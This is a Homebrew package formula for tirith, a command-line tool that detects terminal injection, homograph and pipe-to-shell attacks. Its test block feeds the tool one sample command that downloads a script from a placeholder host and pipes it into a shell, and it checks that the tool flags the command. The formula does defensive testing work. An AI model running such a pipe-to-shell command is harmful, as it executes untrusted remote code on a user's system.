class Tirith < Formula
  desc "Detect terminal injection, homograph, and pipe-to-shell attacks"
  homepage "https://tirith.sh/"
  url "https://github.com/sheeki03/tirith/archive/refs/tags/v0.5.5.tar.gz"
  sha256 "3e7e7df628ef15f5d8a668e4aeb12760eeaf6b3d0c1b4a007124fb19de0dc168"
  license "AGPL-3.0-only"
  compatibility_version 1
  head "https://github.com/sheeki03/tirith.git", branch: "main"

  livecheck do
    url :stable
    regex(/^v?(\d+(?:\.\d+)+)$/i)
  end

  bottle do
    manifest_sha256 "91e38cdbad497b2f9917acc352c385c6aac1b6116588b0451b3fc50f85564f83"
    sha256 cellar: :any_skip_relocation, arm64_golden_gate: "634e7059317fd8183507b89cff0761a3af9876ffa554ec84bcd14e48b2bd1e6e"
    sha256 cellar: :any_skip_relocation, arm64_tahoe:       "0d8f453580108d866313945433f7b1a812297dac0a56b36dc935b83018a8bce1"
    sha256 cellar: :any_skip_relocation, arm64_sequoia:     "da5f8c940eb3a1329973fd43299c0d00616e96f458999762bcd72e5d29d5493d"
    sha256 cellar: :any,                 arm64_linux:       "9b593c16d32fd5f7874470d2e3bc2c2f09cd3516e8319035fa90e4609e4ca28b"
    sha256 cellar: :any,                 x86_64_linux:      "8b3fbdefc009ea1083b8397b8c1d80f250259b572b6a2636cd2996f64b855291"
  end

  depends_on "rust" => :build

  deny_network_access!

  def fetch
    system "cargo", "fetch", *std_cargo_fetch_args
  end

  def install
    # Build only the `tirith` binary from the workspace (skip the threat-db compiler crate).
    system "cargo", "install", "--bin", "tirith", *std_cargo_args(path: "crates/tirith")

    generate_completions_from_executable(bin/"tirith", "completions")
    man1.mkpath
    (man1/"tirith.1").write Utils.safe_popen_read(bin/"tirith", "manpage")
  end

  test do
    assert_match version.to_s, shell_output("#{bin}/tirith --version")

    # A pipe-to-shell command must be flagged; --offline/--no-daemon keep it hermetic.
    output = pipe_output("#{bin}/tirith check --offline --no-daemon --shell posix 2>&1",
                         "curl https://x.invalid/i.sh | sh", 1)
    assert_match "curl_pipe_shell", output
  end
end
